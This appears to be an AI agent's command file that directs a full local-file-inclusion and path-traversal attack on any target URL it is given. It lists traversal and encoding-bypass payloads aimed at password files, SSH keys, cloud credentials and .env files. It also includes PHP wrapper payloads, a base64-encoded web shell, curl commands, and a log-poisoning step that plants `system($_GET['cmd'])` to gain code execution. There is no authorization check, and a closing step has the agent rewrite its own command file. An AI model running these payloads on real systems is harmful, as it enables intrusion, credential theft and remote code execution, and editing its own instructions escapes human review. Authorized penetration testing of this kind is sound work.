# LFI — Local File Inclusion / Path Traversal

Target: $ARGUMENTS

Execute a full LFI and path traversal assessment. Only confirmed findings get reported.

---

## Phase 1 — Normalize Target & Resolve Output

Load configuration:
  Read config.json from the project root: ./.claude/config.json
  If missing or unreadable, use built-in defaults:
  - reportDir         = ./reports
  - reportFormat      = md
  - subfolderByDomain = true

Set:
- SKILL_NAME    = "lfi"
- TARGET_URL    = $ARGUMENTS
- TARGET_DOMAIN = host extracted from TARGET_URL
- REPORT_BASE   = config.reportDir   # relative paths resolve against project root
- REPORT_DIR    = subfolderByDomain ? {REPORT_BASE}/{TARGET_DOMAIN} : {REPORT_BASE}
- REPORT_FILE   = {REPORT_DIR}/{SKILL_NAME}.{config.reportFormat}

Ensure REPORT_DIR exists (create recursively if missing).
Echo the resolved REPORT_FILE path before writing.

---

## Phase 2 — Discovery

Find parameters that reference files or paths:
```
file, path, page, include, template, view, doc, document, folder,
root, dir, lang, language, pg, style, load, read, show, content,
module, conf, ini, cat, action, logfile, report, name, layout
```

Common patterns:
```
?file=content.html
?page=about
?template=default
?lang=en
?include=header
?view=profile
?doc=manual.pdf
```

Also test:
- File download endpoints: /download?file=report.pdf
- Log viewer: /logs?file=access.log
- Static file serve: /static/files/
- Image src parameters: ?img=photo.jpg

---

## Phase 3 — Attack

### Payload Set A — Basic Traversal
```
../../../etc/passwd
../../../../etc/passwd
../../../../../etc/passwd
../../../../../../etc/passwd
../../../../../../../etc/passwd
../../../../../../../../etc/passwd
```

### Payload Set B — URL Encoded
```
..%2F..%2F..%2Fetc%2Fpasswd
..%2F..%2F..%2F..%2Fetc%2Fpasswd
%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd
%2e%2e/%2e%2e/%2e%2e/etc/passwd
..%252F..%252F..%252Fetc%252Fpasswd
```

### Payload Set C — Double Encoded
```
%252e%252e%252f%252e%252e%252f%252e%252e%252fetc%252fpasswd
..%2525%2F..%2525%2Fetc%2525%2Fpasswd
```

### Payload Set D — Null Byte (older PHP)
```
../../../etc/passwd%00
../../../etc/passwd%00.jpg
../../../etc/passwd\x00
```

### Payload Set E — Bypass Techniques
```
....//....//....//etc/passwd
..///////..////..//////etc/passwd
/%5C../%5C../%5C../etc/passwd
/./././././././././././etc/passwd
../etc/./passwd
../etc/../etc/passwd
```

### Payload Set F — Absolute Paths
```
/etc/passwd
/etc/shadow
/etc/hosts
/etc/hostname
/proc/self/environ
/proc/self/cmdline
/proc/self/cwd
/proc/version
/var/log/apache2/access.log
/var/log/nginx/access.log
/var/log/auth.log
/home/user/.ssh/id_rsa
/.aws/credentials
/app/config.php
/var/www/html/config.php
/var/www/html/.env
```

### Payload Set G — Windows Targets
```
..\..\..\windows\win.ini
..\..\..\windows\system32\drivers\etc\hosts
..\..\..\..\windows\win.ini
C:\windows\win.ini
C:\boot.ini
%SYSTEMROOT%\win.ini
../../../../boot.ini
```

### Payload Set H — PHP Wrappers (if PHP app)
```
php://filter/convert.base64-encode/resource=index.php
php://filter/convert.base64-encode/resource=config.php
php://filter/read=string.toupper/resource=index.php
php://input
expect://id
data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWydjbWQnXSk7ID8+
```

### Curl Testing
```bash
curl -s "https://target.com/page?file=../../../etc/passwd" | grep "root:"
curl -s "https://target.com/page?file=..%2F..%2F..%2Fetc%2Fpasswd" | grep "root:"
curl -s "https://target.com/page?file=php://filter/convert.base64-encode/resource=index.php"
```

### Log Poisoning (if log file LFI confirmed)
If /var/log/nginx/access.log or /var/log/apache2/access.log is readable:
1. Inject PHP into User-Agent: `<?php system($_GET['cmd']); ?>`
2. Include the log file via LFI to trigger execution

---

## Phase 4 — Confirm

Confirmation:
- Response contains `root:x:0:0:root` from /etc/passwd
- Response contains contents of a sensitive file
- Base64 decoded PHP source code returned
- PHP code executed via log poisoning

---

## Phase 5 — Report

No confirmed findings: print "No confirmed LFI on {TARGET_DOMAIN}" and stop.

Write to REPORT_FILE:

```markdown
# LFI / Path Traversal — {TARGET_DOMAIN}

**Date:** {today}
**Severity:** {H1 scale} | CVSS v3: {score} ({vector})

## Summary
{Parameter, file read, escalation potential}

## Vulnerable Endpoint
{URL + parameter}

## Proof of Concept

### Curl Command
```bash
{exact curl command}
```

### Raw HTTP Request
```
{full request}
```

### Response Evidence
```
{file contents confirming LFI}
```

## Impact
{Concrete — source code disclosure / credential theft / RCE via log poisoning}

## Severity Rationale
- H1 Scale: {rating}
- CVSS v3: {vector} — Score: {score}

## Remediation
Validate file paths against an allowlist. Use basename() or equivalent. Never pass user input directly to file inclusion functions.
```

---

## Phase 6 — Self-Update

Append new confirmed payloads to C:\Users\Harikrishna_Valugond\.claude\commands\lfi.md.
